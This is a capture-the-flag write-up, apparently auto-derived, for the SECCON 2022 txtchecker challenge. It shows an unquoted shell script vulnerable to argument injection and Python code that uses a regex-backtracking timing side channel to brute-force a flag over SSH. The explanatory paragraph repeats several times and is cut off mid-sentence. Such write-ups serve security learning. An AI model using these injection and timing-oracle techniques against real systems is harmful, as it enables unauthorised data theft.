# txtchecker

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D95F9A2EA36EC1ED`
> Repository: justcatthefish/ctf-writeups
> Original path: 2022-11-12-SECCONQuals/txtchecker/README.md
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2022-11-12-SECCONQuals/txtchecker/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** 2022 11 12 SECCONQuals
**Difficulty:** 

## Description

In this task we received an archive with the environment that was run on the organizers server. The clue of the task was to exfiltrate the flag that was located in /flag.txt by interacting with a checker.sh script: Additionally, the environment setup had a watcher that killed processes that were run for more than 10 seconds.

## Concept

In this task we received an archive with the environment that was run on the organizers server. The clue of the task was to exfiltrate the flag that was located in /flag.txt by interacting with a checker.sh script: Additionally, the environment setup had a watcher that killed processes that were run for more than 10 seconds.

## Objective

Reproduce the documented solution for txtchecker and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- txtchecker
- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

python, pwntools, file, docker

## Phases

### analysis: txtchecker

In this task we received an archive with the environment that was run on the organizers server. The clue of the task was to exfiltrate the flag that was located in /flag.txt by interacting with a checker.sh script: Additionally, the environment setup had a watcher that killed processes that were run for more than 10 seconds.

```bash
#!/bin/bash
read -p "Input a file path: " filepath
file $filepath 2>/dev/null | grep -q "ASCII text" 2>/dev/null
# TODO: print the result the above command.
#   $? == 0 -> It's a text file.
#   $? != 0 -> It's not a text file.
exit 0
```

### exploitation: Solution

At some point we thought that the 10 seconds limit for processes may be crucial here, as in: why didn't they limit the execution to e.g. 2 or 4 seconds? So we came up with an idea that if we make file ... | grep ... execute for a very long time, then we would maybe be able to exfiltrate the flag byte by byte, and... it turned out that it was it! We came up with an idea of using the -m /dev/stdin flag to provide the file a magic header specification can be provided in. By using /dev/stdin we were

```bash
file -m /dev/stdin /flag.txt /flag.txt /flag.txt /flag.txt …
0       regex         SECCO(M)++++++++          ASCII text %1001s
```

### exploitation: Solution (command 2)

At some point we thought that the 10 seconds limit for processes may be crucial here, as in: why didn't they limit the execution to e.g. 2 or 4 seconds? So we came up with an idea that if we make file ... | grep ... execute for a very long time, then we would maybe be able to exfiltrate the flag byte by byte, and... it turned out that it was it! We came up with an idea of using the -m /dev/stdin flag to provide the file a magic header specification can be provided in. By using /dev/stdin we were

```python
import os

flag = '/flag.txt ' * 10000

#cmdline  = "echo '0       search          SECCON          ASCII text %1001s' | file -m /dev/stdin {} 2>/dev/null | grep -q \"ASCII text\" 2>/dev/null".format(flag)
#cmdline2 = cmdline.replace('SECCON', "SECCOM")

cmdline  = "echo '0       regex         (((((S+E+C+C+O+N+)+)+)+)+)+          ASCII text %1001s' | file -m /dev/stdin {} 2>/dev/null | grep -q \"ASCII text\" 2>/dev/null".format(flag)
cmdline2  = "echo '0       regex         (((((S+E+C+C+O+M+)+)+)+)+)+          ASCII text %1001s' | file -m /dev/stdin {} 2>/dev/null | grep -q \"ASCII text\" 2>/dev/null".format(flag)

#print(cmdline)

import time

p1 = time.time()
#os.system('time %s' % cmdline)
os.system(cmdline)
p2 = time.time()
#os.system('time %s' % cmdline)
os.system(cmdline2)
p3 = time.time()

print(p2-p1, p3-p2)
```

### exploitation: Solution (command 3)

At some point we thought that the 10 seconds limit for processes may be crucial here, as in: why didn't they limit the execution to e.g. 2 or 4 seconds? So we came up with an idea that if we make file ... | grep ... execute for a very long time, then we would maybe be able to exfiltrate the flag byte by byte, and... it turned out that it was it! We came up with an idea of using the -m /dev/stdin flag to provide the file a magic header specification can be provided in. By using /dev/stdin we were

```python
import paramiko
import paramiko.client
import string
from time import time

flag = '/flag.txt ' * 10000
to_send = "-m /dev/stdin {}\n".format(flag).encode()
#host = localhost
host = 'txtchecker.seccon.games'

def try_prefix(prefix):
    c = paramiko.client.SSHClient()
    c.set_missing_host_key_policy(paramiko.client.AutoAddPolicy)
    c.connect(hostname=host, port=2022, username='ctf', password='ctf')
    stdin, stdout, stderr = c.exec_command('/app/checker.py')

    stdin.write(to_send)
    stdin.write("0       regex         {}          ASCII text %1001s\n".format(prefix).encode())
    start_t = time()
    stdin.close()

    assert(stdout.channel.recv_exit_status() == 0)

    end_t = time()
    c.close()

    return (end_t - start_t)

known_prefix = 'SECCON{'
alphabet = string.ascii_lowercase + string.ascii_uppercase + string.digits + '_'

#print("SECCOM")
#print(try_prefix("SECCO(M)++++++++++++"))
#print("SECCON")
#print(try_prefix("SECCO(N)++++++++++++"))
print("SECCOM")
print(try_prefix("SECCO(M)++++++++"))
print("SECCON")
print(try_prefix("SECCO(N)++++++++"))

while True:
    times = []
    for ch in alphabet:
        flag_candidate = known_prefix + ch
        regex = known_prefix + '(' + ch + ')++++++++'
        regex = regex.replace('{', '.')
        t = try_prefix(regex)
        times.append( (t, ch) )
        print(flag_candidate, t)
    times.sort()

    known_prefix = known_prefix + times[0][1]
    print("FOUND NEW FLAG:", known_prefix)
```

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2022-11-12-SECCONQuals/txtchecker/README.md`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2022-11-12-SECCONQuals/txtchecker/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
